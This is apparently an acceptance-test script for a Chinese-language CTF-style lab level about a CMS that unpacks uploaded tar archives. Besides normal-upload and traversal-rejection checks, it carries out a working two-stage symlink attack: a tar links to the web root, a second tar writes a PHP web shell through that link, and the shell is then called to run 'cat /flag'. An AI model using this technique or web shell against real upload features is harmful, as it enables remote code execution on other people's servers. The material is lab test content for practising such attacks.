#!/usr/bin/env bash
# 第 25 关验收：正常同步 / 两段式 symlink 写 / 反例 / 无剧透 / 重置
set -uo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
source "$HERE/../../../..//infra/lib.sh"
lab_begin "$HERE" 8125

echo "== 第 25 关 · Folio CMS 目录同步 =="
lab_down; lab_up; lab_wait /healthz.php

upload() {
  curl -sS -o /dev/null -w '%{redirect_url}' -F "package=@$1;filename=$2" "$BASE/upload.php" || true
}

printf '\n[1] 正常业务\n'
mkdir -p "$TMP/normal/assets"
cat > "$TMP/normal/index.html" <<'HTML'
<!doctype html><meta charset="utf-8"><title>秋季活动</title>
<h1>秋季活动</h1><p>新品预览与门店活动。</p>
HTML
printf 'body{background:#f6f7f7;color:#1d2327}\n' > "$TMP/normal/assets/style.css"
tar -cf "$TMP/autumn.tar" -C "$TMP/normal" index.html assets
redir=$(upload "$TMP/autumn.tar" autumn.tar)
assert_contains "$redir" "synced=autumn.tar" "正常同步包上传成功"
page=$(curl -sS "$BASE/index.php")
assert_contains "$page" "autumn.tar" "同步记录出现同步包"
assert_contains "$(curl -sS "$BASE/site/index.html")" "秋季活动" "发布目录可直接访问页面"
assert_contains "$(curl -sS "$BASE/site/assets/style.css")" "#f6f7f7" "发布目录包含样式资源"

printf '\n[2] 反例\n'
mkdir -p "$TMP/direct"
printf '<?php echo "direct"; ?>\n' > "$TMP/direct/direct.php"
tar -cf "$TMP/direct.tar" -C "$TMP/direct" direct.php
redir=$(upload "$TMP/direct.tar" direct.tar)
assert_contains "$redir" "synced=direct.tar" "脚本文件可以进入发布包"
direct=$(curl -sS "$BASE/site/direct.php" || true)
assert_contains "$direct" "direct" "发布目录按静态文件返回"
assert_not_contains "$direct" "flag{" "发布目录中的脚本不执行"
python3 - "$TMP/bad.tar" <<'PY'
import sys, tarfile, io
t = tarfile.open(sys.argv[1], 'w')
info = tarfile.TarInfo('../evil.php')
data = b'<?php echo "bad"; ?>'
info.size = len(data)
t.addfile(info, io.BytesIO(data))
t.close()
PY
redir=$(upload "$TMP/bad.tar" bad.tar)
assert_contains "$redir" "error=path" "带父目录的同步包被拒绝"
assert_eq "$(curl -sS -o /dev/null -w '%{http_code}' "$BASE/evil.php")" "404" "被拒绝的条目没有写到发布目录之外"

printf '\n[3] 第一段：链接条目\n'
mkdir -p "$TMP/stage1"
ln -s /var/www/html "$TMP/stage1/shared"
tar -cf "$TMP/stage1.tar" -C "$TMP/stage1" shared
redir=$(upload "$TMP/stage1.tar" stage1.tar)
assert_contains "$redir" "synced=stage1.tar" "链接包被正常同步"
assert_eq "$(curl -sS -o /dev/null -w '%{http_code}' "$BASE/uploads/shell.php")" "404" "仅第一段不会产生目标文件"

printf '\n[4] 第二段：借链接写入\n'
mkdir -p "$TMP/stage2/shared/uploads"
printf '<?php echo shell_exec($_GET[0] ?? "id"); ?>\n' > "$TMP/stage2/shared/uploads/shell.php"
tar -cf "$TMP/stage2.tar" -C "$TMP/stage2" shared
redir=$(upload "$TMP/stage2.tar" stage2.tar)
assert_contains "$redir" "synced=stage2.tar" "第二段同步包处理完成"
out=$(curl -sS "$BASE/uploads/shell.php?0=cat%20/flag" || true)
assert_contains "$out" "$FLAG" "第二段通过链接写入媒体目录并执行读 flag"
assert_contains "$(curl -sS "$BASE/index.php")" "stage2.tar" "同步记录保留两段任务"

printf '\n[5] 无剧透\n'
lab_spoiler / /index.php /site/index.html /_folio/assets/admin.js
page=$(curl -sS "$BASE/index.php")
assert_not_contains "$page" "symbolic" "页面不含链接类型说明"
assert_not_contains "$page" "symlink" "页面不含链接术语"
assert_not_contains "$page" "tarfile" "页面不含解包库名称"
assert_not_contains "$page" "CVE-" "页面不含 CVE 编号"

printf '\n[6] 重置\n'
lab_reset; lab_wait /healthz.php
assert_contains "$(curl -sS "$BASE/index.php")" "还没有同步记录" "重置后任务列表归零"
redir=$(upload "$TMP/autumn.tar" again.tar)
assert_contains "$redir" "synced=again.tar" "重置后正常同步仍然成立"
redir=$(upload "$TMP/stage1.tar" stage1.tar)
assert_contains "$redir" "synced=stage1.tar" "重置后第一段仍然成立"
redir=$(upload "$TMP/stage2.tar" stage2.tar)
assert_contains "$redir" "synced=stage2.tar" "重置后第二段仍然成立"
out=$(curl -sS "$BASE/uploads/shell.php?0=cat%20/flag" || true)
assert_contains "$out" "$FLAG" "重置后仍能读到 flag"

lab_finish
